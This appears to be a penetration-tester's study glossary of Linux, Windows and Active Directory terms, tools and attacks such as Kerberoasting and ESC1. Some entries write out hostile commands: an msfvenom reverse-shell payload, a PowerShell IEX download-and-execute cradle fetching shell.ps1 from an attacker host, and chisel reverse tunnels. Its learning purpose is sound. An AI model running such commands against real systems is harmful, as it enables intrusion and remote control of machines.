# Glossario
Linux terms and commands glossary

venv - Virtual Environment. Python virtual environment that uses its own Python interpreter, installed packages, and pip configuration. Used to isolate dependencies between projects. For example, one project may use Flask 2.x while another uses Flask 3.x without conflicts. Source: https://docs.python.org/3/library/venv.html

bin (linux) - Traditional Linux directory used to store executable programs and scripts.

activate (venv) - Script created inside a Python virtual environment used to activate it and configure environment variables such as PATH and VIRTUAL_ENV.

source - Shell built-in command used to execute a script inside the current shell session. When a script is executed normally, a subprocess is created and any environment changes disappear when it exits. The source command prevents this behavior, allowing changes such as those made by activate to remain in the current session. Equivalent to ". venv/bin/activate". Source: https://www.gnu.org/software/bash/manual/bash.html

asyncua - Python library for communicating with OPC UA systems. Allows reading, writing, browsing the address space, and invoking methods on OPC UA servers. Source: https://opcua-asyncio.readthedocs.io

uaread (asyncua) - CLI tool from the AsyncUA package used to read the value of an OPC UA node.

uawrite (asyncua) - CLI tool from the AsyncUA package used to write a value to an OPC UA node.

uals (asyncua) - CLI tool from the AsyncUA package used to list the OPC UA address space, similar to the ls command.

uacall (asyncua) - CLI tool used to invoke methods exposed by an OPC UA server.

node (opc ua) - Basic OPC UA element. A node can represent an object, variable, method, type, or reference and is identified by a NodeId.

OPC UA - Open Platform Communications Unified Architecture. Industrial communication protocol widely used in SCADA, ICS, and IoT environments to exchange data between devices, sensors, controllers, and applications. Source: https://opcfoundation.org/about/opc-technologies/opc-ua/

Javascript - Interpreted programming language widely used for frontend and backend web development. Source: https://developer.mozilla.org/en-US/docs/Web/JavaScript

Node.js (Javascript) - JavaScript runtime environment built on Google's V8 engine. Allows JavaScript applications to run outside the browser using an event-driven architecture and asynchronous I/O. While it can serve HTTP requests, it does not fully replace dedicated web servers such as Apache or Nginx. Source: https://nodejs.org

React (Javascript) - JavaScript library used to build user interfaces through reusable components. Source: https://react.dev

Asynchronous I/O - Execution model where an application can continue performing other tasks while waiting for input/output operations such as file access, network communication, or database queries.

ldap - Lightweight Directory Access Protocol. Protocol used to access and manage directory services such as Active Directory. Ldap can query information about many of the objects of the Domain Controler, such as Users, Groups, Computers, SPN's and the Domain itself. Main protocol used by scrappers that work with Bloodhound. Source: https://datatracker.ietf.org/doc/html/rfc4511 - DELEGATE_HTB

ldapsearch - Command-line tool used to query LDAP directories. Common flags: -x (simple authentication), -H (LDAP server URI), -D (Bind DN), -w (Bind DN password), -b (Base DN). Source: https://www.openldap.org/software/man.cgi?query=ldapsearch

SMB - Server Message Block. Network protocol used to share files, printers, and other resources. Based on a client-server architecture and supports user authentication. Source: https://learn.microsoft.com/en-us/windows-server/storage/file-server/file-server-smb-overview

smbpasswd - Samba utility used to manage SMB user passwords. Source: https://www.samba.org/samba/docs/current/man-html/smbpasswd.8.html

evil-winrm - Remote administration tool for Windows systems using the WinRM protocol. Source: https://github.com/Hackplayers/evil-winrm

reg (windows) - Command-line utility used to query and modify the Windows Registry. Source: https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/reg

save (windows) - reg subcommand used to export a registry hive to a file.

hive (windows) - Logical structure or file containing a section of the Windows Registry database.

MCP (Model Context Protocol) - Open protocol that enables AI models to communicate with external data sources, tools, and services. Source: https://modelcontextprotocol.io

opt (linux) - Directory typically used to install optional or third-party software packages.

ss (linux) - Socket Statistics. Utility used to display network sockets and associated processes. Common flags include TCP sockets (-t), UDP sockets (-u), listening sockets (-l), associated processes (-p), and numeric addresses/ports (-n). Source: https://man7.org/linux/man-pages/man8/ss.8.html

ps (linux) - Process Status. Command used to display information about running processes. Source: https://man7.org/linux/man-pages/man1/ps.1.html

Jupyter - Open-source web application used to create and execute interactive documents containing code, text, mathematical formulas, visualizations, and output in a single file. Source: https://jupyter.org

cron - Daemon responsible for executing scheduled tasks periodically. Typically runs continuously in the background. Source: https://man7.org/linux/man-pages/man8/cron.8.html

cronjob - Scheduled task executed by the cron service. Definitions are usually stored in crontab files or directories such as /etc/cron.d.

incron - Utility similar to cron but triggered by filesystem events using inotify. It can execute actions when files or directories are created, modified, or deleted. Source: https://inotify.aiken.cz/incron.html

touch - touch grass

touch (linux) - Command used to create empty files or update file access and modification timestamps. Source: https://man7.org/linux/man-pages/man1/touch.1.html

stat - Command used to display file metadata such as size, permissions, ownership, and timestamps. Source: https://man7.org/linux/man-pages/man1/stat.1.html

spool - Temporary storage location where data waits to be processed by another service. Common examples include print queues, email queues, and scheduled task queues.

log - Chronological record of events generated by a system, service, or application. Acts as the "journal" of a program.

.war (java) - Web Application Archive. Package format used to distribute Java web applications for deployment on application servers such as Apache Tomcat, WildFly, Jetty, or GlassFish. Source: https://docs.oracle.com/javaee/7/tutorial/packaging003.htm

proxy (reverse proxy web) - Intermediate service that receives client requests and forwards them to backend servers. Common examples include Apache HTTP Server, Nginx, and HAProxy. Source: https://docs.nginx.com/nginx/admin-guide/web-server/reverse-proxy/

xml - eXtensible Markup Language. Markup language used to store, structure, and transport data in a format readable by both humans and machines. Characteristics include extensibility, hierarchical structure, portability, and self-describing tags. Source: https://www.w3.org/XML/

FTP - File Transfer Protocol. Tool provided by TCP/IP protocol. It allows remote transfer of files and folders between computers, where one acts as a server and the other acts as a client. Default port is 21 and commands are very, very similar to bash commads. It can be accessed bia curl and other tools of http protocols. https://www.geeksforgeeks.org/computer-science-fundamentals/file-transfer-protocol-ftp/ https://linuxize.com/cheatsheet/ftp/

Path Traversal - Also known as Directory Traversal or "dot-dot-slash" attack. A vulnerability that allows an attacker to access files or directories outside the application's intended directory by manipulating file paths. It commonly uses sequences such as "../" (Linux) or "..\" (Windows) to navigate up the filesystem hierarchy and access sensitive files. The attack is not limited to the web root directory and may allow access to any file that the application's permissions permit. Source: https://owasp.org/www-community/attacks/Path_Traversal

Domain - A logical grouping of computers, users, and other network resources that are centrally managed under a common administration and security policy. In Microsoft environments, domains are typically managed through Active Directory and allow centralized authentication, authorization, and resource sharing across the network. Source: https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/virtual-dc/active-directory-domain-services-overview

DC - Domain Controller. A server that maintains directory service information for a domain, including users, authentication credentials, groups, computers, and enterprise security policies. Domain Controllers host Active Directory Domain Services (AD DS) and authenticate users and computers within the domain. Source: https://www.techtarget.com/searchwindowsserver/definition/domain-controller

AD - Active Directory. Microsoft's directory service for Windows domains. It stores and manages information about network resources such as users, computers, groups, printers, and security policies, and provides authentication and authorization services across the network. Source: https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/virtual-dc/active-directory-domain-services-overview

Immutability - The property of an object or dataset that prevents it from being modified or deleted after creation. In backup systems, immutability ensures that backups cannot be altered, overwritten, or removed during a defined retention period, protecting them from accidental deletion, malicious activity, and ransomware attacks. Source: https://www.ibm.com/think/topics/immutable-backups

Veeam - Data protection, backup, disaster recovery, and ransomware recovery software company. Its products are used to create, manage, replicate, and restore backups for physical, virtual, cloud, and hybrid environments. Source: https://www.veeam.com

Backup - A copy of data, system state, configuration, or application data stored separately from the original source to enable recovery in the event of data loss, corruption, hardware failure, accidental deletion, or cyberattacks. Source: https://www.ibm.com/topics/backup

Hydra - Commonly known as THC Hydra. Open-source password auditing and credential brute-forcing tool capable of testing username and password combinations against numerous network services and protocols, including SSH, FTP, SMB, RDP, HTTP authentication, LDAP, and others. Frequently used during penetration testing and security assessments to identify weak credentials. Source: https://github.com/vanhauser-thc/thc-hydra

NFS - Network File System - Protocol used so a user can access files and directories stored on another computer over a network. The client and server do not necessarily need to be on the same local network, as long as they can communicate over the network. Follows a client-server architecture. The NFS server exports(shares) one or more directories. The client requests access to an exported directory. The server verifies whether the client is authorized to mount the share. Applications can then read, write and modify files on the remote server as if they were stored locally. https://cmdref.net/os/linux/disk/nfs.html

Mounting - The act of making a filesystem or storage device accessible through a directory in an operating system. It can be done via a GUI or the command line. The process works differently for each protocol or filesystem, such as SMB (Windows) and NFS.

showmount - Command used to query NFS servers and display their shared(exported) directories.

Runtime error - A runtime error is an error that happens while a program is running, after it has been compiled. It can be caused by bugs or unexpected conditions, such as invalid input, attempting to access invalid memory, dividing by zero, or trying to access a file or resource that does not exist. https://www.geeksforgeeks.org/dsa/runtime-errors/

SSRF (Server Side Request Forgery) - A vulnerability where an attacker can cause a server-side application to make requests to unintended destinations. This can potentially allow the attacker to access internal services that are not directly accessible from the Internet, such as internal APIs, administrative interfaces, or cloud metadata services. https://portswigger.net/web-security/ssrf

API (Application Programming Interface) - Basically, a set of rules and interfaces that allows software components to communicate with each other, usually through defined requests and responses. REST is one common architectural style used for web APIs, but APIs can use many different technologies and protocols. It can be useful to check for /api directories and subdirectories such as /api/version, /api/v1, /api/v2, /api/v3, etc.

SID (Security Identifier) - A unique identifier used by Windows to identify security principals, such as users, computers and groups. A user does not receive a new SID each time they log in; the SID is associated with the account. There are also well-known SIDs that identify predefined groups and users. An example of a SID is: S-1-5-21-2748195630-3917268451-1053847296-4827. S means this string is a SID. 1 indicates the revision level, which specifies the SID format; the commonly used revision is 1. 5 is the identifier authority, which in this case represents NT Authority. 21-2748195630-3917268451-1053847296 is the domain or computer identifier, which identifies the security authority that issued the SID. For a local account, this corresponds to the local computer; for a domain account, it corresponds to the domain. 4827 is the RID (Relative Identifier), which identifies the specific security principal within that security authority. https://www.majorgeeks.com/content/page/what_is_a_security_identifier_(sid)_and_how_to_find_it.html

INI file - is a configuration file for computer software that consists of plain text with a structure and syntax comprising key–value pairs organized in sections. Can hold de default config for a lot of thing inside said software. Some software can use conf, config or cnf extensions instead. https://en.wikipedia.org/wiki/INI_file

telnet - TELNET is a type of protocol that enables local computer to connect to the remote computer. It is used as a standard TCP/IP protocol for virtual terminal service which is provided by ISO. The computer which starts the connection is known as the local computer. The computer which is being connected to i.e. which accepts the connection known as the remote computer. During telnet operation, whatever is being performed on the remote computer will be displayed by the local computer. Telnet operates on a client/server principle. https://www.geeksforgeeks.org/computer-networks/introduction-to-telnet/ can be turned into powershell with poershell(command)

impacket - Python3 module to easily build and dissect network protocols. Impacket is a collection of Python3 classes focused on providing access to network packets. Impacket allows Python3 developers to craft and decode network packets in simple and consistent manner. It includes support for low-level protocols such as IP, UDP and TCP, as well as higher-level protocols such as NMB and SMB. Impacket is highly effective when used in conjunction with a packet capture utility or package such as Pcapy. Packets can be constructed from scratch, as well as parsed from raw data. Furthermore, the object oriented API makes it simple to work with deep protocol hierarchies https://www.kali.org/tools/impacket/

Impacket changepasswd - `changepasswd.py` is an Impacket script used to change or reset passwords for domain accounts in Windows environments. It supports multiple protocols, including SMB and RPC-based password changes, allowing penetration testers to modify account credentials remotely when they have the necessary permissions. It can be useful during Active Directory assessments when testing account access or managing compromised credentials. - https://github.com/fortra/impacket

telnet (command) - Telnet serves as a command line interface (CLI) tool that allows logging in and communication with a system through a TCP/IP network. Users can issue commands on a remote machine as Telnet users can log into a machine over a TCP/IP network with the use of Telnet addresses (e.g. telnet://user@hostname). https://www.geeksforgeeks.org/linux-unix/telnet-command-in-linux/

Scheduled Task - bsically cronjobs for windows check Mailing for usefull commands.

.odt files - libreoffice files.

socket - network theme for an endpoint that let's two programs conversate with eachother over the network.

wget - free software that asslows for downloading web data. Supports http, https and ftp. https://pt.wikipedia.org/wiki/Wget

strings - command line interface tool that allows us to extract strings from something such as an executable, pdf or image file. https://www.commandinline.com/strings-command-cheat-sheet/

zip2john - extracts info from a zaip file and converts it to a crackcable format by john there are many*2john tool, depending on the zip types.

John the ripper - decrypting tool that work on the cpu. Tkaes severeal formats. https://techearl.com/john-the-ripper-cheat-sheet

.pst file - outlook data  file. Can contain emails and other data files.

readpst - file that reads pst files in unix systems.

runas - tool that allows oneuser in windows ro run a process as if he were another user, such as admin. Opens a new cmd windows that the given command is executed. -https://procedimento.com.br/artigo/como-usar-o-comando-runas-no-windows-exemplos-de-script

whoami - command line tool that reveals info about current user and group https://windowsreport.com/whoami-windows/

Write-Output - echo for windows 

type - cat for windows

dpapi - data protection API - is a simple cryptographic application programming interface available as a built-in component in Windows 2000 and later versions of Microsoft Windows operating systems. In theory, the Data Protection API can enable symmetric encryption of any kind of data; in practice, its primary use in the Windows operating system is to perform symmetric encryption of asymmetric private keys, using a user or system secret as a significant contribution of entropy. A detailed analysis of DPAPI inner-workings was published in 2011 by Bursztein et al. Dpapi abuse is doccumented here : https://4l3xbb.github.io/Cyb3rBook/002-PENTESTING/WINDOWS-PENTESTING/DPAPI-ABUSE

.lnk - An LNK file is a Windows shortcut, which points to and is used to open another file, folder, or application. It contains information about the object to which it points, including the object's type, location, and filename. You can create a shortcut to a file, folder, or application by right-clicking that object and selecting Create shortcut. (In Windows 11, you must first select Show more options.) -  https://fileinfo.com/extension/lnk We can get a lot info from them using: https://github.com/HarmJ0y/pylnker

ExploitDB - exploit database - Online exploit database containing many PoC's for most varied software and hardware. Can be queried directly by kali via the searchsploit command. https://www.exploit-db.com/ https://en.wikipedia.org/wiki/ExploitDB

searchsploit - tool that queries exploitdb directly from the command line. Usage example: 'searchsploit apache'. Usefull flags: -x (let's you see the exploit) and -m (makes a copy of the exploit. https://github.com/SploitHQ/searchsploit

msfvenom - metasploit framework tool that is capable of crafting payloads https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html. Example command: msfvenom -a x86 -p windows/shell_reverse_tcp LHOST=10.10.14.20 LPORT=443 -b '\x00\x0A\x0D' -f python -v payload 

\x00 -	NULL
\x0A -	Line Feed (LF)
\x0D -	Carriage Return (CR)

Process - OS - is a program in execution, When in disk we say program after execution we say process. Each processes has a PID, each process also has a Virtual adress EX: 0x00401000. The OS translates this address into physical memory, giving processess memory isolation.

Stack - region of virtual memory. Keeps function calls and temporary data associated with those calls. For example print(). The buffer is tipically stored inside the stack. When teh function returns the memory of the satck is released.

Heap - Place for dinamically allocated memory, It has Persistence untill freed.

Chisel - tunnieling tool chisel client 10.10.14.3:8000 R:80:127.0.0.1:80 	Listen on attack on 80, forward to localhost port 80 on client
chisel client 10.10.14.3:8000 R:4444:10.10.10.240:80 	Listen on attack on 4444, forward to 10.10.10.240 port 80
chisel client 10.10.14.3:8000 R:socks 

.dll - dinamic link library - contains compiled functions, drivers, or other data that multiple Windows programs can use. Many Windows programs use DLL files to perform common functions. Multiple programs can even use the same DLL files at the same time. May ve vehicles for malware given that the program that uses the DLL might runas admin. They are like exes, but not directly executable. It is called during runtime. To check how it was compiled use "file". https://fileinfo.com/extension/dll https://stackoverflow.com/questions/124549/what-exactly-are-dll-files-and-how-do-they-work

.lib - Generic data library - this is a more common library such as the ones used by python but they are static they don't change once compiled. .lib are called called during compilation - https://fileinfo.com/extension/lib

icacls - Windows command-line utility used to view, modify, back up, and restore file and directory permissions through Windows Access Control Lists (ACLs). https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/icacls

iex - this command takes a file and execute it in windows - IEX (New-Object Net.WebClient).DownloadString('http://<your-ip>:<you-port>/shell.ps1')

tasklist - shows processes in windoes cmd, the /v flag makes it more specific

List of powershell commands.
Full command - Alias
Get-Process - gps

Select-Object - select

Get-ChildItem - gci

Where-Object - where or ?

ForEach-Object - foreach or %

Get-Content - gc

Get-Service - gsv

Get-Command - gcm

Get-Help - help

Set-Location - cd or sl

Get-Location - pwd or gl

Clear-Host - cls or clear

ILSpy - ILSpy is the open-source .NET assembly browser and decompiler. It is designed to convert compiled .NET assemblies back into readable C# source code, while also providing a comprehensive metadata explorer and assembly analysis tools. - https://deepwiki.com/icsharpcode/ILSpy - https://github.com/icsharpcode/ILSpy

sc qc <service> - windows privesc - this only works with SERVICES, not files, this'll tell me what file is being executed once I read BINARY_PATH_NAME
  This displays the service configuration, including:
- SERVICE_NAME — service name.
- BINARY_PATH_NAME — executable path and arguments. The path needs to be quopted unless it risks escaping.
- SERVICE_START_NAME — account running the service, such as LocalSystem. If it is localsystem it's being run as system, easy.
- START_TYPE — whether the service starts automatically, manually, or is disabled.

AccessChk - accesschk.exe - checks for permissions and other stuff in windows. For example this: accesschk.exe /accepteula -uvwqk checks for write permissions on a given service https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk

NT AUTHORITY\INTERACTIVE" group : essentially all logged users.

registry - windows - A windows database that contains keys also called HKLM (containers, similar to folders), values (named pieces of data inside those containers), data (the actual information stored inside each value), permissions (who can read or modify keys and their values). The database is used to store configuration data that Windows, users, services, and applications can read or modify.
  * ImagePath: which executable is configured for the service.
  * Start: how the service is configured to start.
    0	Boot	Started by the boot loader; typically used for boot-start drivers.
    1	System	Started by the operating system during system initialization; typically used for drivers.
    2	Automatic	Windows starts the service automatically during startup.
    3	Manual (Demand Start)	The service starts when requested, for example by the Service Control Manager.
    4	Disabled	The service cannot be started normally until it is re-enabled.
  * ObjectName: which account the service is configured to run under.

HKLM - Run - HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run keeps the autorun contents.

.msi file - windows - An MSI file is a Windows installer package file. Can be converted from msi to exe. It's used by some versions of Windows when installing updates from Windows Update, as well as by other installer tools. https://www.lifewire.com/msi-file-4142884

NetExec - NetExec is an open-source network service exploitation and enumeration tool used primarily for penetration testing and Active Directory security assessments. It allows security professionals to enumerate network services, test credentials, identify users and shares, and execute commands remotely through protocols such as SMB, LDAP, WinRM, MSSQL, and SSH. It is the successor to CrackMapExec (CME). - https://www.netexec.wiki/ - https://github.com/Pennyw0rth/NetExec https://gist.github.com/strikoder/99635df00444bbf5fc90ca83ec8051a0

Computer Account (Computer acc) - A computer account is an Active Directory (AD) account assigned to a computer or server joined to a domain. It allows the machine to authenticate to the domain and access network resources under its own identity. Computer accounts are typically identified by a trailing $ in their names (e.g., BANKING$). They can have associated Service Principal Names (SPNs), Kerberos authentication capabilities, and permissions over AD objects and network resources. Depending on the domain configuration, they may also be relevant to attacks involving Kerberos delegation, Service Ticket extraction (Kerberoasting), and Active Directory Certificate Services (AD CS).

LDAP (Lightweight Directory Access Protocol) - LDAP is a network protocol used to access, query, and manage directory services, such as Microsoft Active Directory (AD). It allows clients to retrieve information about directory objects, including users, groups, computers, organizational units (OUs), and their attributes. During penetration testing, LDAP is commonly used to enumerate Active Directory users, group memberships, domain information, permissions, and configuration details. - https://ldap.com/ - https://learn.microsoft.com/en-us/windows/win32/adsi/active-directory-service-interfaces

AD CS (Active Directory Certificate Services) - AD CS is a Microsoft Windows Server role that provides Public Key Infrastructure (PKI) functionality within an Active Directory environment. It allows organizations to issue, manage, and validate digital certificates used for authentication, encryption, and digital signatures. During penetration testing, misconfigured Certificate Authorities (CAs), certificate templates, enrollment permissions, and certificate mapping can introduce security weaknesses that attackers may exploit to obtain certificates and potentially escalate privileges or impersonate domain accounts. - https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/active-directory-certificate-services-overview - https://www.thehacker.recipes/ad/movement/adcs/

Certipy - Certipy is an open-source Python-based tool designed to enumerate, exploit, and abuse misconfigurations in Active Directory Certificate Services (AD CS). It allows penetration testers to identify vulnerable certificate templates, enumerate Certificate Authorities (CAs), request certificates, and exploit certificate-based authentication weaknesses to impersonate domain users or escalate privileges. It supports several AD CS attack techniques, including ESC1, ESC2, ESC3, ESC4, and others. - https://github.com/ly4k/Certipy - https://github.com/ly4k/Certipy/wiki

Certificate Authority (CA) - A Certificate Authority is a trusted entity responsible for issuing, signing, and managing digital certificates. In Active Directory Certificate Services (AD CS), a CA validates certificate requests according to configured policies and certificate templates before issuing certificates to users, computers, or services. These certificates can be used for authentication, encryption, and digital signatures. During penetration testing, misconfigurations in CA settings, enrollment permissions, or certificate templates can introduce vulnerabilities that allow attackers to obtain certificates and potentially impersonate other domain accounts. - https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/active-directory-certificate-services-overview - https://www.thehacker.recipes/ad/movement/adcs/

ESC1 - ESC1 is an Active Directory Certificate Services (AD CS) vulnerability that occurs when a certificate template is misconfigured, allowing low-privileged users to request certificates and specify an alternative identity (such as another domain user's UPN) in the certificate request. If the template permits client authentication and does not enforce the required security restrictions, an attacker may be able to request a certificate representing a privileged account, such as a Domain Administrator, and use it to authenticate as that account. This can lead to privilege escalation and full domain compromise. - https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation - https://www.thehacker.recipes/ad/movement/adcs/esc1

Kerberos - Kerberos is a network authentication protocol used to securely verify the identity of users and computers over an insecure network. It uses a ticket-based authentication system, allowing clients to authenticate to services without repeatedly transmitting their passwords. In Active Directory environments, Kerberos is the default authentication protocol and relies on a Key Distribution Center (KDC), typically running on a Domain Controller, to issue Ticket-Granting Tickets (TGTs) and Service Tickets (TGSs). During penetration testing, Kerberos is particularly relevant to attacks such as Kerberoasting, AS-REP Roasting, Pass-the-Ticket, and delegation abuse. - https://web.mit.edu/kerberos/ - https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-authentication-overview - DELEGATE-HTB

SPN - Service Principal Name - unique identifier used by Kerberos to associate a service running on a computer or server with the Active Directory account responsible for that service. An SPN tells Kerberos which AD account a particular service belongs to. An Active Directory has many services, such as: A Domain Controller. A file server. A SQL database server. A web application server. When a service needs to be authenticated by kerberos to be used, an SPN identifies the service so that Kerberos can locate the corresponding AD account and issue the appropriate service ticket. SPN's generally follow this format: SERVICE/HOSTNAME. Some examples are: HTTP/webserver.delegate.vl and MSSQLSvc/sqlserver.delegate.vl:1433. Servi, hostname associated to the service and port. SPN's are stored as an atribute of the object named: servicePrincipalName. The servicePrincipalName MSSQLSvc/sqlserver.delegate.vl:1433 indicates that the MSSQLSvc is associated with the sqlserver hostname (account). - DELEGATE_HTB [https://learn.microsoft.com/en-us/windows/win32/ad/service-principal-names](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-kile/04033bd5-913c-4c78-a398-b549b09e65d9 https://learn.microsoft.com/en-us/windows/win32/ad/service-principal-names DELEGATE_HTB) https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-kile/04033bd5-913c-4c78-a398-b549b09e65d9 

CIFS - Common Internet Filesystem - is a network file-sharing protocol based on SMB (Server Message Block). It allows computers to access files and folders shared over a network. CIFS is also a recognized Kerberos service type and file-sharing service type. SMB is the protocol used for file sharing; CIFS is an older SMB dialect, but CIFS also remains a commonly used Kerberos SPN service-class name. https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-cifs/56412e46-786f-4909-a4a1-dfcb98865f91

Kerberoasting - is an Active Directory attack that allows an authenticated domain user to request Kerberos service tickets for accounts associated with SPNs, then attempt to crack those tickets offline to recover the accounts' passwords. You generally don't need administrative privileges to perform Kerberoasting. A normal authenticated domain user can request service tickets for SPN-registered accounts. After authenticating to the domain, an attacker requests a service ticket for an SPN associated with a target service account. The KDC returns a ticket containing data encrypted with a key derived from that account's password. The attacker obtains this ticket directly through the Kerberos response and uses offline password cracking to attempt to recover the account's password. No listener or traffic interception is required. There are a fwe permissions to look for when performing this attack and the objective is allways to modify servicePrincipalName.

Targeted Kerberoasting - Targeted Kerberoasting is a variation of Kerberoasting in which an attacker deliberately adds an SPN to a user account that doesn't already have one, provided they have sufficient permissions to modify that account. The objective is to make a specific account eligible for Kerberoasting and then attempt to recover its password through offline cracking. 
Bloodhound - 
